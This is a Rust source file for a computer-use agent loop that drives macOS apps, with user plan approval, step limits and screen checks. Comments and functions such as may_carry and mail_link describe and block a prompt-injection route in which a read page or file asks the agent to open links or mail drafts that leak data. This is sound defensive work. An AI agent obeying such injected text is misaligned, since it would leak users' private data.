// The computer-use task loop (Labs), as the Python prototype's `DesktopTask`
// (`host/sessions/desktop.py`): model step -> policy check -> worker action
// -> wait for the screen -> next step.
//
// History is appended, never pruned, so the model server's prefix cache
// keeps working. Screen text reaches the model only inside <screen>, as
// data. A run of the Python loop, recorded call by call, is replayed
// against this one (tests/fixtures/desktop-runs.json).

use std::collections::{HashMap, HashSet, VecDeque};
use std::fmt::Write as _;
use std::future::Future;
use std::pin::Pin;
use std::sync::{Arc, LazyLock};
use std::time::Duration;

use regex::Regex;
use serde_json::{Map, Value, json};
use tokio::sync::{mpsc, watch};
use tokio::task::JoinHandle;

use super::Computer;
use super::client::WorkerError;
use super::policy::{PASTES, Target, Verdict, browses, check};
use super::prompt::{self, FINDER, MAIL, SAFARI, SHORTCUTS, TEXTEDIT};
use super::reply::{self, plain, py_str, window_title};
use super::screen::{compact, delta, screens};
use super::travel;
use crate::noise::{casefold, space};

pub const MAX_STEPS: usize = 30;
pub const MAX_SECONDS: u32 = 300;
const FEED_WAIT_MS: u64 = 1500;
/// Between actions of one reply: the read after the last one still waits
/// the full time.
const MID_WAIT_MS: u64 = 400;
const FOCUS_WAIT_S: f64 = 0.4;
/// A read this new, with nothing sent to the engine since, is not made again.
const FRESH_S: f64 = 0.2;
/// A look whose read took this long has the model read the screen early.
const WARM_READ_S: f64 = 1.0;
/// The longest a look waits for the screen to stop changing.
const SETTLE_S: f64 = 6.0;
/// A web page's boxes showed typed text seconds after the keys: the send
/// button waits this long for it.
const TYPED_WAIT_S: f64 = 5.0;
/// A box that suggests as you type lists its choices a moment after the keys.
const SUGGEST_WAIT_S: f64 = 1.0;
/// How long an opened page, file or document has to show up in its app's
/// window titles.
const SIGNAL_SECONDS: f64 = 5.0;
/// One reply per model round; a Calculator sum is six clicks.
const MAX_ACTIONS: usize = 6;
/// The first plan and two changes of it.
const MAX_PLANS: usize = 3;
const MAX_ALWAYS: usize = 100;
/// Quick steps whose output the model must read to answer.
const REPORTS: [&str; 6] = [
    "read_file",
    "list_files",
    "find_files",
    "list_shortcuts",
    "list_apps",
    "run_shortcut",
];
const TOUCHES: [&str; 8] = [
    "type_text",
    "click",
    "press_key",
    "fill_form",
    "menu",
    "paste",
    "new_document",
    "save_text",
];
/// One engine action, then a read of the app.
const PLAIN: [&str; 5] = ["open_app", "click", "type_text", "press_key", "scroll"];
/// File actions that take paths: no Finder window.
const PATH_OPS: [&str; 11] = [
    "list_files",
    "rename_file",
    "copy_file",
    "trash_files",
    "read_file",
    "zip_files",
    "mail_draft",
    "move_files",
    "new_folder",
    "find_files",
    "save_text",
];
const FIELD_ROLES: [&str; 7] = [
    "text field",
    "text area",
    "combo box",
    "search field",
    "pop up button",
    "textfield",
    "textarea",
];
const YES_NO: &[&str] = &["yes", "no"];
const APP_CHOICES: &[&str] = &["session", "always", "no"];

pub type Fut<'a, T> = Pin<Box<dyn Future<Output = T> + Send + 'a>>;

/// What a task needs around it: the engine worker, the model, the user and
/// a clock. The host brings the real ones; the tests replay a Python run.
pub trait Desk: Send + Sync {
    /// One call to the engine worker.
    fn worker<'a>(&'a self, op: &'a str, args: Value) -> Fut<'a, Result<Value, WorkerError>>;
    /// Posts a chat request (`messages`, `temperature`, perhaps
    /// `max_tokens`) to the computer-use model: the status and the body,
    /// or `None` when the server cannot be reached.
    fn model(&self, body: Value) -> Fut<'_, Option<(u16, String)>>;
    /// Sends an event to the app (`step`).
    fn emit<'a>(&'a self, name: &'a str, data: Value) -> Fut<'a, ()>;
    /// Asks the user; the answer is one of `choices`, or "no".
    fn ask<'a>(
        &'a self,
        kind: &'a str,
        label: &'a str,
        choices: &'static [&'static str],
    ) -> Fut<'a, &'static str>;
    /// Seconds on a clock that only goes forward.
    fn now(&self) -> f64;
    fn sleep(&self, seconds: f64) -> Fut<'_, ()>;
    /// The model runs on this Mac.
    fn local(&self) -> bool;
    /// The model takes screenshots (OPENVOICE_CUA_IMAGES).
    fn images(&self) -> bool;
}

/// How a task ended: `status` is done, stopped, limit, refused or failed.
#[derive(Debug, Clone, PartialEq)]
pub struct Outcome {
    pub status: &'static str,
    pub result: String,
    pub steps: usize,
    pub ms: u64,
    /// The apps the user approved "Always" during the task.
    pub always_apps: Vec<String>,
    /// The apps approved for this session, these included.
    pub session_apps: HashSet<String>,
}

/// Why the loop stops early: the task's end, or a worker error on its way
/// to whoever handles it.
enum Stop {
    End(&'static str, String),
    Worker(WorkerError),
}

impl From<WorkerError> for Stop {
    fn from(e: WorkerError) -> Self {
        Self::Worker(e)
    }
}

type Step<T> = Result<T, Stop>;

fn end<T>(status: &'static str, result: impl Into<String>) -> Step<T> {
    Err(Stop::End(status, result.into()))
}

/// Other worker errors come from a model mistake: told to it, the task goes on.
fn fatal(e: &WorkerError) -> bool {
    e.code == "worker_failed" || e.code == "not_started"
}

/// Python's `repr()` of a string.
fn repr(s: &str) -> String {
    static HIDDEN: LazyLock<Regex> =
        LazyLock::new(|| Regex::new(r"[\p{C}\p{Zl}\p{Zp}\p{Zs}]").unwrap());
    let quote = if s.contains('\'') && !s.contains('"') {
        '"'
    } else {
        '\''
    };
    let (mut out, mut one) = (String::from(quote), [0u8; 4]);
    for c in s.chars() {
        match c {
            '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            ' ' => out.push(' '),
            c if c == quote => {
                out.push('\\');
                out.push(c);
            }
            c if HIDDEN.is_match(c.encode_utf8(&mut one)) => {
                let n = c as u32;
                let _ = match n {
                    0..0x100 => write!(out, "\\x{n:02x}"),
                    0x100..0x10000 => write!(out, "\\u{n:04x}"),
                    _ => write!(out, "\\U{n:08x}"),
                };
            }
            c => out.push(c),
        }
    }
    out.push(quote);
    out
}

/// The first `n` characters.
fn head(s: &str, n: usize) -> String {
    s.chars().take(n).collect()
}

/// `s` for a question: of a long one the start and the end, and its length.
fn shown(s: &str) -> String {
    let long = s.chars().count();
    if long <= 300 {
        return s.to_owned();
    }
    let end: String = s.chars().skip(long - 100).collect();
    format!("{} … {end} ({long} characters)", head(s, 200))
}

/// The values of a list once each, in the order they first came.
fn once(list: impl IntoIterator<Item = String>) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    for x in list {
        if !out.contains(&x) {
            out.push(x);
        }
    }
    out
}

/// A list of file paths the model sent: one to `most`, none blank.
fn paths(given: Option<&Value>, least: usize, most: usize) -> Option<Vec<String>> {
    let list = given?.as_array()?;
    let files: Vec<String> = list
        .iter()
        .map(|f| {
            f.as_str()
                .filter(|f| !f.trim_matches(space).is_empty())
                .map(str::to_owned)
        })
        .collect::<Option<_>>()?;
    (least..=most).contains(&files.len()).then_some(files)
}

/// "a.pdf, b.pdf" for the paths' last parts.
fn file_names(files: &[String]) -> String {
    let name = |f: &String| {
        let f = f.trim_end_matches('/');
        f.rsplit_once('/').map_or(f, |(_, name)| name).to_owned()
    };
    files.iter().map(name).collect::<Vec<_>>().join(", ")
}

fn text_of(seen: &Value) -> &str {
    seen["text"].as_str().unwrap_or("")
}

fn role_of(target: &Value) -> &str {
    target["role"].as_str().unwrap_or("")
}

fn name_of(target: &Value) -> &str {
    target["name"].as_str().unwrap_or("")
}

/// A read's focused element, when it names one.
fn focus_of(seen: &Value) -> Option<&str> {
    seen["focus"].as_str().filter(|f| !f.is_empty())
}

/// A read's targets by ref, lowest first: the order the worker lists them
/// in (this crate's JSON objects sort their keys as text).
fn targets(seen: &Value) -> Vec<(&str, &Value)> {
    let mut all: Vec<(&str, &Value)> = seen["targets"]
        .as_object()
        .map(|t| t.iter().map(|(r, t)| (r.as_str(), t)).collect())
        .unwrap_or_default();
    all.sort_by_key(|(r, _)| (r.parse::<u64>().unwrap_or(u64::MAX), *r));
    all
}

/// A pattern that starts at the element `r` of a read, as Python's
/// `(?m)(?:^|\s){ref}` followed by `rest`.
fn at_ref(r: &str, rest: &str) -> Regex {
    Regex::new(&format!(
        r"(?m)(?:^|[\s\x1c-\x1f]){}{rest}",
        regex::escape(r)
    ))
    .unwrap()
}

/// Whether the user said `address`, as a whole: "dana@x.co" is not said with
/// "dana@x.com".
fn was_said(said: &str, address: &str) -> bool {
    let part = |c: char| c.is_ascii_alphanumeric() || "_%+-@".contains(c);
    let (said, address) = (said.to_lowercase(), address.to_lowercase());
    !address.is_empty()
        && said.match_indices(&address).any(|(at, found)| {
            let before = said[..at].chars().next_back();
            let mut after = said[at + found.len()..].chars();
            let next = after.next();
            !before.is_some_and(|c| part(c) || c == '.')
                && !next.is_some_and(part)
                && !(next == Some('.') && after.next().is_some_and(part))
        })
}

/// Whether opening the web link `url` could tell a site something the user
/// did not say: the site is not one they named, or the link's query has words
/// that are not theirs. A page or a file that was read can ask for such a
/// link, with what else was read in it.
/// shortcut: a site counts as named by its name alone ("YouTube") under the
/// common endings only; under any other the user has to say the whole address.
fn may_carry(url: &str, said: &str) -> bool {
    const ENDINGS: &[&str] = &["com", "org", "net", "edu", "gov"];
    // The names of a search's words; any other can itself carry something.
    const KEYS: &[&str] = &["q", "query", "search", "search_query", "k", "s", "p"];
    const PATHS: &[&str] = &["/", "/search", "/results", "/s"];
    let Ok(url) = reqwest::Url::parse(url) else {
        return true;
    };
    let Some(host) = url.host_str() else {
        return true;
    };
    if !url.username().is_empty() || url.password().is_some() || url.fragment().is_some() {
        return true;
    }
    let labels: Vec<&str> = host.split('.').collect();
    // Only that very site: with "google.com" said, script.google.com runs
    // code of anyone's, and "dana-90000." before an address tells its owner.
    let bare = host.strip_prefix("www.").unwrap_or(host);
    // Another port can be another service.
    let site = match url.port() {
        Some(port) => format!("{bare}:{port}"),
        None => bare.to_owned(),
    };
    let whole = was_said(said, &site) || was_said(said, &format!("www.{site}"));
    let lower = said.to_lowercase();
    let words: Vec<&str> = (lower.split(|c: char| !c.is_ascii_alphanumeric()))
        .filter(|w| !w.is_empty())
        .collect();
    // "this page" also names thispage.net, which anyone can own: by its name
    // alone, only a site's front page and its search open without a question.
    let by_name = url.port().is_none()
        && PATHS.contains(&url.path())
        && matches!(labels[..], [name, ending] | ["www", name, ending] if ENDINGS.contains(&ending) && {
            let name = name.replace('-', "");
            words.contains(&&*name) || words.windows(2).any(|two| two.concat() == name)
        });
    let theirs = url.query_pairs().all(|(key, value)| {
        KEYS.contains(&&*key)
            && value
                .split(|c: char| !c.is_alphanumeric())
                .all(|word| word.is_empty() || was_said(said, word))
    });
    !(whole || by_name) || !theirs
}

/// Whether typing `text` in a browser could tell a site something the user
/// did not say, as `may_carry` for a link: it is an address that could, or
/// has a word that is not theirs. A day they said may be written another way
/// ("January 5" as "2027-01-05"); `year` is this one.
fn text_carries(text: &str, said: &str, year: i64) -> bool {
    let text = text.trim();
    if was_said(said, text) {
        return false;
    }
    if !text.contains(char::is_whitespace) && text.contains('.') {
        let url = match text.contains("://") {
            true => text.to_owned(),
            false => format!("https://{text}"),
        };
        if reqwest::Url::parse(&url).is_ok_and(|u| u.has_host()) {
            return may_carry(&url, said);
        }
    }
    let month = |w: &str| {
        let named = |m: &&str| w.len() > 2 && m.to_lowercase().starts_with(w);
        reply::MONTHS.iter().position(named)
    };
    let lower = said.to_lowercase();
    // "12th" is 12.
    let days: Vec<usize> = (lower.split(|c: char| !c.is_ascii_alphanumeric()))
        .filter_map(|w| {
            let day = ["st", "nd", "rd", "th"]
                .iter()
                .find_map(|e| w.strip_suffix(e));
            day.unwrap_or(w).parse().ok()
        })
        .collect();
    let months: Vec<usize> = (lower.split(|c: char| !c.is_ascii_alphabetic()))
        .filter_map(month)
        .collect();
    let theirs = |word: &str| {
        let small = word.parse::<usize>().ok().filter(|_| word.len() < 3);
        was_said(said, word)
            || small.is_some_and(|n| days.contains(&n) || n > 0 && months.contains(&(n - 1)))
            || month(&word.to_lowercase()).is_some_and(|m| months.contains(&m))
            || [year, year + 1].iter().any(|y| word == y.to_string())
    };
    (text.split(|c: char| !c.is_alphanumeric())).any(|word| !word.is_empty() && !theirs(word))
}

/// The mail link for `rest`, what follows "mailto:", with only the addresses
/// that the user said, wherever the link has them, and the headers a draft
/// needs: a mail app may read others, such as a file to attach.
fn mail_link(rest: &str, said: &str) -> String {
    let decoded = |text: &str| {
        let (mut out, mut i) = (Vec::new(), 0);
        while let Some(&byte) = text.as_bytes().get(i) {
            let hex = text.get(i + 1..i + 3).filter(|_| byte == b'%');
            let code = hex.and_then(|hex| u8::from_str_radix(hex, 16).ok());
            out.push(code.unwrap_or(byte));
            i += if code.is_some() { 3 } else { 1 };
        }
        String::from_utf8_lossy(&out).into_owned()
    };
    let kept = |list: &str| {
        let list = decoded(list);
        let known = list
            .split([',', ';'])
            .map(str::trim)
            .filter(|a| was_said(said, a));
        let mut out = String::new();
        for address in known {
            if !out.is_empty() {
                out.push(',');
            }
            for byte in address.bytes() {
                if byte.is_ascii_alphanumeric() || b"@._+-".contains(&byte) {
                    out.push(byte as char);
                } else {
                    let _ = write!(out, "%{byte:02X}");
                }
            }
        }
        out
    };
    let (to, query) = rest.split_once('?').unwrap_or((rest, ""));
    let mut headers = Vec::new();
    for header in query.split('&') {
        let (key, value) = header.split_once('=').unwrap_or((header, ""));
        match decoded(key).to_lowercase().as_str() {
            "subject" | "body" => headers.push(header.to_owned()),
            key @ ("to" | "cc" | "bcc") => {
                let list = kept(value);
                if !list.is_empty() {
                    headers.push(format!("{key}={list}"));
                }
            }
            _ => {}
        }
    }
    let query = if headers.is_empty() {
        String::new()
    } else {
        format!("?{}", headers.join("&"))
    };
    format!("mailto:{}{query}", kept(to))
}

/// What the element `r` shows as its value.
fn value_at(r: &str, text: &str) -> Option<String> {
    at_ref(r, r" [^\n|]*?Value: ([^\n|]*?)(?:, [A-Z][a-z]+:|$)")
        .captures(text)
        .map(|c| c[1].trim_matches(space).trim_matches('"').to_owned())
}

/// The option the menu `r` shows.
fn menu_at(r: &str, text: &str) -> Option<String> {
    at_ref(r, r" pop up button[^\n]*?Value: ([^,\n]*)")
        .captures(text)
        .map(|c| c[1].trim_matches(space).to_owned())
}

/// Whether the element `r` shows `value`. The engine writes a value with a
/// comma, a quote or a line break in it as a JSON string.
fn holds(r: &str, text: &str, value: &str) -> bool {
    let shown = r#" [^\n|]*?Value: ("(?:[^"\\\n]|\\.)*"|[^\n,]*)"#;
    at_ref(r, shown).captures(text).is_some_and(|c| {
        let shows = serde_json::from_str(&c[1]).unwrap_or_else(|_| c[1].to_owned());
        plain(&shows) == plain(value)
    })
}

/// Python's `_EMPTY_INPUT.findall`: the names of the text boxes that are
/// empty and not disabled.
fn empty_inputs(text: &str) -> Vec<String> {
    // No look-ahead in this regex crate: "disabled" is checked by hand,
    // and the search goes on one character later, as Python's does.
    static BOX: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(concat!(
            r"(?m)(?:^|[\s\x1c-\x1f])\d+ [^(\n|]*\(([^)\n]*text-input[^)\n]*)\) ",
            r#"([^,\n|]+)[^\n|]*?Value: """#
        ))
        .unwrap()
    });
    let (mut out, mut at) = (Vec::new(), 0);
    while let Some(found) = BOX.captures_at(text, at) {
        let whole = found.get(0).unwrap();
        if found[1].contains("disabled") {
            at = whole.start()
                + text[whole.start()..]
                    .chars()
                    .next()
                    .map_or(1, char::len_utf8);
            continue;
        }
        out.push(found[2].trim_matches(space).to_owned());
        at = whole.end();
    }
    out
}

/// Python's `_DIALOG.finditer`: each dialog's ref and the lines under it.
fn dialogs(text: &str) -> Vec<(String, String)> {
    // No back-reference in this regex crate: the lines indented under a
    // dialog are gathered by hand.
    static HEAD: LazyLock<Regex> =
        LazyLock::new(|| Regex::new(r"^([\t ]*)(\d+) [a-z ]*\bdialog\b").unwrap());
    let lines: Vec<&str> = text.split('\n').collect();
    let (mut out, mut i) = (Vec::new(), 0);
    // The last piece has no line break after it, so it starts no dialog.
    while i + 1 < lines.len() {
        let Some(head) = HEAD.captures(lines[i]) else {
            i += 1;
            continue;
        };
        let (mut body, mut j) = (String::new(), i + 1);
        while j < lines.len()
            && lines[j]
                .strip_prefix(&head[1])
                .is_some_and(|rest| rest.starts_with(['\t', ' ']))
        {
            body.push_str(lines[j]);
            if j + 1 < lines.len() {
                body.push('\n');
            }
            j += 1;
        }
        out.push((head[2].to_owned(), body));
        i = j;
    }
    out
}

/// The apps read so far, in the order they were first read.
#[derive(Default)]
struct Seen(Vec<(String, Value)>);

impl Seen {
    fn get(&self, app: &str) -> Option<&Value> {
        self.0.iter().find(|(a, _)| a == app).map(|(_, v)| v)
    }

    fn set(&mut self, app: &str, value: Value) {
        match self.0.iter_mut().find(|(a, _)| a == app) {
            Some(entry) => entry.1 = value,
            None => self.0.push((app.to_owned(), value)),
        }
    }

    fn remove(&mut self, app: &str) {
        self.0.retain(|(a, _)| a != app);
    }
}

/// The operations that only look. Every other one changes something.
const LOOKS: [&str; 8] = [
    "read",
    "focus",
    "feed_wait",
    "list_apps",
    "list_files",
    "find_files",
    "read_file",
    "list_shortcuts",
];

/// What became of the last operation that changes something.
#[derive(Clone, Copy)]
enum Acted {
    No,
    Yes,
    Unknown,
}

/// What a form's field must show when the form is sent.
enum Want<'a> {
    /// A text box: this text, or nothing.
    Text(&'a str),
    /// A box that suggests: a text with this in it.
    Part(&'a str),
    /// A menu: this option.
    Option(String),
}

impl Want<'_> {
    /// What the element `r` shows, and whether that is it.
    fn check(&self, r: &str, text: &str) -> (Option<String>, bool) {
        let shows = match self {
            Want::Option(_) => menu_at(r, text),
            _ => value_at(r, text),
        };
        let set = match self {
            Want::Text(value) => holds(r, text, value),
            Want::Part(value) => (shows.as_ref()).is_some_and(|s| plain(s).contains(&plain(value))),
            Want::Option(value) => (shows.as_ref()).is_some_and(|s| plain(s) == plain(value)),
        };
        (shows, set)
    }
}

pub struct Task {
    desk: Arc<dyn Desk>,
    opts: Computer,
    stopped: watch::Receiver<bool>,
    spoken: mpsc::UnboundedReceiver<String>,
    session_apps: HashSet<String>,
    messages: Vec<Value>,
    /// The apps whose tips the task's own words brought.
    tipped: HashSet<&'static str>,
    steps: usize,
    always_apps: Vec<String>,
    /// Everything the user said for this task: an email address must come
    /// from it.
    said: String,
    /// The words it started with, and the date then.
    task: String,
    today: (i64, i64, i64),
    /// Links opened in this task: one is never opened twice.
    urls: HashSet<String>,
    /// The plan's steps left (`None`: no plan, the model sends actions each
    /// round).
    plan: Option<VecDeque<Value>>,
    /// What the model works on now ("look", "fix" or "final"); `None` while
    /// the host runs steps.
    working: Option<&'static str>,
    k: usize,
    findings: Vec<String>,
    ran: Vec<Value>,
    /// Apps changed since the model last saw them.
    touched: HashSet<String>,
    /// A step's output waits to be read.
    report: bool,
    plans: usize,
    /// Replies in a row whose every action failed, and their error codes.
    failing: usize,
    codes: Vec<String>,
    heard: Vec<String>,
    notes: Vec<String>,
    screens: Vec<(String, String)>,
    image: Option<String>,
    seen: Seen,
    sent: HashSet<String>,
    names: HashMap<String, String>,
    display: HashMap<String, String>,
    deadline: f64,
    /// The app last read and when, until anything else is sent to the
    /// engine; how long that read took.
    read_at: (Option<String>, f64),
    read_s: f64,
    /// The plan step that runs now is not read after.
    skip_read: bool,
    /// The plan ends with the step that runs now, and no model turn follows.
    ends: bool,
    /// A request that has the model server read the next input early.
    warming: Option<JoinHandle<()>>,
    /// The screen changed since the model chose this reply's refs.
    changed: bool,
    /// The targets and focus the model saw.
    shown: HashMap<String, Value>,
    shown_focus: HashMap<String, Option<String>>,
    last: Option<Value>,
    repeats: usize,
    /// The app last acted on; whether a done was checked.
    last_app: Option<String>,
    checked: bool,
    /// The empty boxes the last look showed, until the model acts.
    empty: Vec<String>,
    /// The plan looks at the app right after the step that runs now.
    look_next: bool,
    /// The last reply had a failed action.
    trouble: bool,
    acted: Acted,
    /// The action that runs now was written after the model had seen
    /// something of this Mac; and the plan was.
    informed: bool,
    plan_informed: bool,
    /// What the user let the form that is filled now type.
    agreed: HashSet<String>,
    year: i64,
    /// What `copy_text` last put on the clipboard.
    copied: Option<String>,
    /// While a form is filled: the app, and the engine's number for the
    /// form's window, `None` once that is gone. With no window named, the
    /// engine reads and types into the one it dealt with last.
    window: Option<(String, Option<u64>)>,
    /// The last type_text was the engine's own write, no keys.
    direct: bool,
    wait_ms: u64,
    fulls: HashSet<String>,
    sent_text: HashMap<String, String>,
}

impl Task {
    /// A task in the user's words. `stopped` turns true to stop it;
    /// `spoken` brings what the user says while it runs; `today` is the
    /// date as (year, month, day).
    pub fn new(
        task: &str,
        opts: Computer,
        desk: Arc<dyn Desk>,
        stopped: watch::Receiver<bool>,
        spoken: mpsc::UnboundedReceiver<String>,
        session_apps: HashSet<String>,
        today: (i64, i64, i64),
    ) -> Self {
        let lower = task.to_lowercase();
        let tipped: HashSet<&'static str> = prompt::TIP_NAMES
            .iter()
            .filter(|(_, word)| lower.contains(word))
            .map(|(app, _)| *app)
            .collect();
        let mut tips: Vec<&'static str> = tipped.iter().copied().collect();
        tips.sort_unstable();
        let mut notes = vec![
            format!("Task: {task}"),
            reply::today_note(today.0, today.1, today.2),
        ];
        notes.extend(
            tips.iter()
                .filter_map(|app| prompt::app_tips(app))
                .map(str::to_owned),
        );
        Self {
            desk,
            opts,
            stopped,
            spoken,
            session_apps,
            messages: vec![json!({"role": "system", "content": prompt::SYSTEM})],
            tipped,
            steps: 0,
            always_apps: Vec::new(),
            said: task.to_owned(),
            task: task.to_owned(),
            today,
            urls: HashSet::new(),
            plan: None,
            working: None,
            k: 0,
            findings: Vec::new(),
            ran: Vec::new(),
            touched: HashSet::new(),
            report: false,
            plans: 0,
            failing: 0,
            codes: Vec::new(),
            heard: Vec::new(),
            notes,
            screens: Vec::new(),
            image: None,
            seen: Seen::default(),
            sent: HashSet::new(),
            names: HashMap::new(),
            display: HashMap::new(),
            deadline: 0.0,
            read_at: (None, 0.0),
            read_s: 0.0,
            skip_read: false,
            ends: false,
            warming: None,
            changed: false,
            shown: HashMap::new(),
            shown_focus: HashMap::new(),
            last: None,
            repeats: 0,
            last_app: None,
            checked: false,
            empty: Vec::new(),
            look_next: false,
            trouble: false,
            acted: Acted::No,
            informed: false,
            plan_informed: false,
            agreed: HashSet::new(),
            year: today.0,
            copied: None,
            window: None,
            direct: false,
            wait_ms: FEED_WAIT_MS,
            fulls: HashSet::new(),
            sent_text: HashMap::new(),
        }
    }

    /// Runs the task to its end.
    pub async fn run(mut self) -> Outcome {
        let t0 = self.desk.now();
        self.deadline = t0 + f64::from(MAX_SECONDS);
        let (status, result) = match self.go().await {
            Ok(result) => ("done", result),
            Err(Stop::End(status, result)) => (status, result),
            Err(Stop::Worker(e)) => ("failed", format!("Failed: {}", e.code)),
        };
        if let Some(warming) = self.warming.take() {
            warming.abort();
        }
        let ms = ((self.desk.now() - t0) * 1000.0) as u64;
        Outcome {
            status,
            result,
            steps: self.steps,
            ms,
            always_apps: self.always_apps,
            session_apps: self.session_apps,
        }
    }

    /// What the user said since the last look at it.
    fn listen(&mut self) {
        while let Ok(text) = self.spoken.try_recv() {
            self.said.push('\n');
            self.said.push_str(&text);
            self.heard.push(text);
        }
    }

    fn limits(&self) -> Step<()> {
        if *self.stopped.borrow() {
            return end("stopped", "Stopped.");
        }
        if self.desk.now() >= self.deadline {
            return end(
                "limit",
                format!("Stopped at the {MAX_SECONDS}-second limit."),
            );
        }
        Ok(())
    }

    fn name(&self, app: &str) -> String {
        self.display
            .get(app)
            .cloned()
            .unwrap_or_else(|| app.to_owned())
    }

    async fn go(&mut self) -> Step<String> {
        // Every task asks for its plan first.
        let mut planned = false;
        loop {
            if self.plan.is_some()
                && self.working.is_none()
                && let Some(result) = self.run_plan().await?
            {
                return Ok(result);
            }
            self.limits()?;
            if self.steps >= MAX_STEPS {
                return end("limit", format!("Stopped at the {MAX_STEPS}-step limit."));
            }
            self.steps += 1;
            let message = self.user_message();
            self.messages.push(message);
            self.shown = (self.seen.0.iter())
                .map(|(app, r)| (app.clone(), r["targets"].clone()))
                .collect();
            self.shown_focus = (self.seen.0.iter())
                .map(|(app, r)| (app.clone(), focus_of(r).map(str::to_owned)))
                .collect();
            let (raw, cut) = self.model().await?;
            // Every message after the first tells what an action gave.
            self.informed = self.steps > 1;
            self.messages
                .push(json!({"role": "assistant", "content": raw}));
            if cut {
                // Its start can hold whole actions; without the rest they
                // are not what was meant.
                self.notes.push(
                    "Your reply was cut off, so nothing in it ran. Send a shorter one.".into(),
                );
                continue;
            }
            let reply = match reply::parse(&raw) {
                Ok(reply) => reply,
                Err(wrong) => {
                    self.notes
                        .push(format!("Your reply was not valid: {wrong}."));
                    continue;
                }
            };
            let steps = reply.get("plan").and_then(Value::as_array);
            if let Some(steps) = steps.filter(|s| s.iter().all(Value::is_object)) {
                self.plans += 1;
                if self.plans > MAX_PLANS {
                    // "close the map": 13 new plans in 20 s, none of them run
                    return end("limit", "Stopped: the agent kept changing its plan.");
                }
                if !planned {
                    planned = true;
                    let say = reply["say"].as_str().unwrap_or("");
                    let label = if say.is_empty() {
                        let all: Vec<String> = steps.iter().map(|x| self.describe(x)).collect();
                        all.join("; ")
                    } else {
                        say.to_owned()
                    };
                    if self.ask("plan", &label, YES_NO).await? != "yes" {
                        return end("refused", "The user declined the plan.");
                    }
                }
                // A new plan replaces the steps left.
                self.plan = Some(steps.iter().cloned().collect());
                self.plan_informed = self.informed;
                self.working = None;
                continue;
            }
            let done = reply.get("done").and_then(Value::as_str);
            if done.is_some() && !self.empty.is_empty() {
                // In the app the 8B took a "Find flights from Toronto to
                // Montreal" deal link on the page for the search it was
                // asked for, with "Where to?" still empty: one question
                // back, any form.
                self.notes.push(format!(
                    "You said done, but these boxes on the screen are still empty: {}. If the task gives values for any of them, send one fill_form now; if not, reply done again.",
                    self.empty.join(", ")
                ));
                self.empty.clear();
                continue;
            }
            if let Some(done) = done {
                // A failed action may not have run.
                let app = (self.last_app.clone())
                    .or_else(|| self.seen.0.last().map(|(app, _)| app.clone()));
                let Some(app) = app.filter(|_| !self.checked && self.trouble) else {
                    if self.working.is_none() {
                        return Ok(done.to_owned());
                    }
                    // The step the model worked on is finished; the next
                    // one gets its own check.
                    if !self.findings.iter().any(|f| f == done) {
                        self.findings.push(done.to_owned());
                    }
                    self.working = None;
                    self.checked = false;
                    continue;
                };
                // A model's done was often what it meant to do, not what
                // happened: one look at the app as it is now.
                self.checked = true;
                self.read(&app, "tree").await?;
                self.observe(&app, true);
                self.notes.push(
                    "You said done. Here is the app now: if it shows the task is done, reply done again with what it shows; if not, keep going."
                        .into(),
                );
                continue;
            }
            // Temperature 0: a reply that didn't work comes back the same
            // until the context is full.
            self.empty.clear();
            let mut actions = reply["actions"].as_array().cloned().unwrap_or_default();
            let same = Value::Array(actions.clone());
            self.repeats = if self.last.as_ref() == Some(&same) {
                self.repeats + 1
            } else {
                0
            };
            self.last = Some(same);
            if self.repeats == 2 {
                return end("limit", "Stopped: the agent was repeating itself.");
            }
            if self.repeats > 0 {
                self.notes.push(
                    "You sent the same actions again; they did not get the task done. Try another way."
                        .into(),
                );
            }
            if actions.len() > MAX_ACTIONS {
                // Rejecting the reply made a small model resend it to the
                // step limit.
                actions.truncate(MAX_ACTIONS);
                self.notes.push(format!(
                    "Only the first {MAX_ACTIONS} actions ran; send at most {MAX_ACTIONS}."
                ));
            }
            let op = |x: &Value| x["op"].as_str().unwrap_or("").to_owned();
            if actions.iter().any(|x| PATH_OPS.contains(&op(x).as_str()))
                && actions.iter().any(|x| op(x) == "open_folder")
            {
                // The model opened a Finder window before every file
                // action: seconds and a window nobody asked for.
                actions.retain(|x| op(x) != "open_folder");
                self.notes.push(
                    "open_folder skipped: file actions take paths and need no Finder window."
                        .into(),
                );
            }
            // "calculate 25 times 24, then close it" came as open_app +
            // quit_app in one reply, then "it showed 600": an app is quit
            // only in a reply that does nothing else to it, so its result
            // is seen first.
            let early = (0..actions.len()).find(|&i| {
                op(&actions[i]) == "quit_app"
                    && actions[..i]
                        .iter()
                        .any(|y| y.get("app") == actions[i].get("app"))
            });
            if let Some(i) = early {
                actions.remove(i);
                self.notes.push(
                    "quit_app skipped: it came after actions on that app in the same reply. Read their result first; quit in your next reply."
                        .into(),
                );
            }
            let ops: Vec<String> = actions.iter().map(op).collect();
            if !planned {
                planned = true;
                let say = reply["say"].as_str().unwrap_or("");
                let label = if say.is_empty() {
                    ops.join(", ")
                } else {
                    say.to_owned()
                };
                if self.ask("plan", &label, YES_NO).await? != "yes" {
                    return end("refused", "The user declined the plan.");
                }
            }
            self.changed = false;
            self.trouble = false;
            // A done after these actions gets its own look, also when one
            // before them had it.
            self.checked = false;
            self.fulls.clear();
            // The compact screens the model had.
            let (before, first) = (self.sent_text.clone(), self.screens.len());
            let (mut failed, count) = (Vec::new(), actions.len());
            let mut tried = 0;
            for (i, a) in actions.into_iter().enumerate() {
                tried += 1;
                self.wait_ms = if i + 1 == count {
                    FEED_WAIT_MS
                } else {
                    MID_WAIT_MS
                };
                let (a, fresh) = self.at_new_focus(a).await?;
                // A name is looked up in the newest read; a ref holds while
                // it names the control the model saw.
                let stale = self.changed
                    && (op(&a) == "click_point"
                        || a.get("ref").is_some() && !fresh && !self.holds(&a));
                self.acted = Acted::No;
                let note = if stale {
                    // Refs belong to the read the model saw.
                    "skipped: the screen changed; read again".to_owned()
                } else {
                    match self.act(&a).await {
                        Ok(note) => note,
                        Err(Stop::Worker(e)) if !fatal(&e) => self.went_wrong(&e),
                        Err(e) => return Err(e),
                    }
                };
                let unclear = note.starts_with("unclear");
                // "ok: Safari now shows ..." went well.
                self.trouble |= !note.starts_with("ok");
                if unclear || note.starts_with("failed") || note.starts_with("skipped") {
                    failed.push(
                        note.split_once(": ")
                            .map_or(note.as_str(), |x| x.1)
                            .to_owned(),
                    );
                }
                self.notes.push(format!("{}: {note}", op(&a)));
